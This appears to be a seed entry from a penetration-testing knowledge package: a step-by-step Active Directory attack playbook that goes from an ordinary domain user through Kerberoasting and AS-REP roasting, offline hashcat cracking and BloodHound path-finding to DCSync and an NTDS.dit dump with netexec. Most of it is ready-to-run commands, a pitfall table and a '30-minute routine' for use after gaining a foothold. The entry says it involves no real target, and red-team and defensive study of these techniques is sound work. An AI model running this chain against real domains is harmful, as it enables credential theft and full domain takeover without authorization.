# [seed] Kerberoasting → offline cracking → DA

## Scenario category
Pentest / AD attack

## Target overview
You have ordinary domain user credentials and the target domain has service accounts configured with SPNs. Use Kerberoasting to obtain a TGS, crack it offline, and after recovering the plaintext password use BloodHound to find a path straight to DA.

## Full execution chain

1. Establish a domain foothold (any ordinary user, no local admin needed)
2. Enumerate SPNs
   ```bash
   GetUserSPNs.py domain.local/user:Pass123 -dc-ip 10.0.0.1 -request -outputfile tgs.hash
   ```
3. See which accounts have SPNs configured (usually SQL Server / IIS / custom service accounts)
4. Crack offline
   ```bash
   hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
   ```
5. Recover some svc account password → use BloodHound to find reachable paths from that account
6. If the account is in a Tier 0 group (Domain Admins / Server Operators / Backup Operators) → DCSync directly
7. If not, but it can RDP/WinRM onto some critical host → get in, dump with mimikatz, chain up to DA

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| GetUserSPNs returns nothing | Current user lacks permission to read SPNs | Any ordinary domain user can; likely a wrong -dc-ip or PreAuth not working | 20min |
| Cracking yields nothing for hours | Strong password | 1) Change wordlist (rockyou.txt + corp keywords)  2) Use GPU (hashcat -d 1)  3) Try the OneRuleToRuleThemAll ruleset | hours |
| Password obtained but login fails | Credentials expired or case-sensitive | Validate first with nxc: `nxc smb dc.local -u svc -p 'Pass'` | 10min |
| BloodHound has no data | Collection missed GPO/ACL | `bloodhound-python -c All` must include All; new BHCE recommends `--zip` | 30min |
| AS-REP Roasting finds no targets | Few accounts have "Do not require Kerberos preauth" | Run `GetNPUsers.py` separately: ` -usersfile users.txt -no-pass` | 15min |

## Toolchain findings

- **impacket-GetUserSPNs** is the de facto standard, more cross-platform than PowerView
- **netexec (nxc)** is the CrackMapExec successor, fast, with built-in spider_plus / lsassy / ntds modules
- **BloodHound Community Edition (BHCE)** is the new version, much faster than old BloodHound
- The **OneRuleToRuleThemAll** ruleset works best for password cracking
- **bloodyAD** is a new-generation AD tool focused on "low-privilege ACL abuse for privilege escalation"

## Key code/commands

Full Kerberoasting flow:

```bash
# 1. Validate credentials
nxc smb 10.0.0.1 -u user -p 'Pass123' -d domain.local

# 2. Extract TGS
GetUserSPNs.py domain.local/user:Pass123 -dc-ip 10.0.0.1 \
  -request -outputfile tgs.hash

# 3. Hit AS-REP along the way
GetNPUsers.py domain.local/ -dc-ip 10.0.0.1 \
  -usersfile users.txt -no-pass -format hashcat \
  -outputfile asrep.hash

# 4. Offline cracking
hashcat -m 13100 tgs.hash rockyou.txt -r OneRuleToRuleThemAll.rule  # TGS-Rep
hashcat -m 18200 asrep.hash rockyou.txt                              # AS-Rep

# 5. Collect BloodHound data after getting the password
bloodhound-python -u user -p 'Pass123' -d domain.local -ns 10.0.0.1 -c All --zip

# 6. Find a path: mark the svc account as Owned, look at Shortest Path to DA
```

If the svc account has SeBackupPrivilege on the DC:

```bash
nxc smb dc.domain.local -u svc -p 'CrackedPass' --ntds
# Dump NTDS.dit directly
```

## Improvement suggestions for this package

- `pentest-tools/references/network-attack-defense.md` should have a complete Kerberoasting chapter
- BloodHound CE is now mainstream; bootstrap-manifest should explicitly install `bloodhound-ce-cli`
- Add `pentest-tools/references/ad-cheatsheet.md` covering the 6 major AD attacks (Kerberoasting / AS-REP / DCSync / DCShadow / Constrained Delegation / Resource-Based Constrained Delegation / ESC1-ESC15) on one page

## Reusable patterns/script snippets

**Standard 30-minute routine after a domain foothold**:

```text
1. nxc smb to validate credentials + auto spider shares
2. GetUserSPNs + GetNPUsers in one go
3. bloodhound-python -c All collection
4. Crack offline in parallel (GPU running)
5. While waiting, browse BloodHound for Tier 0 / Pre-built attack paths
6. Password cracked → mark Owned → re-query paths
```

**AD Kerberos hashcat mode cheat sheet**:

| Mode | Purpose |
|------|------|
| 13100 | Kerberos TGS-Rep (Kerberoasting) |
| 18200 | Kerberos AS-Rep (AS-REP Roasting) |
| 5500  | NetNTLMv1 |
| 5600  | NetNTLMv2 (captured by Responder) |
| 19600 | Kerberos TGS-Rep (AES128) |
| 19700 | Kerberos TGS-Rep (AES256) |

## Evolution actions
- [ ] Add ad-cheatsheet.md
- [ ] Check nxc / bloodhound-ce / bloodyAD status in tool-index
- [x] Routing matrix already includes Kerberos / Kerberoasting

## Environment info
- Kali 2026.x, impacket 0.12+, netexec 1.x, hashcat 6.2+
- Target AD: Windows Server 2019/2022, domain functional level 2016+
- Attack position: any in-domain foothold (ordinary domain user)

## Sanitization requirements
This entry is seed data written from public AD attack technique patterns and involves no real target domain.
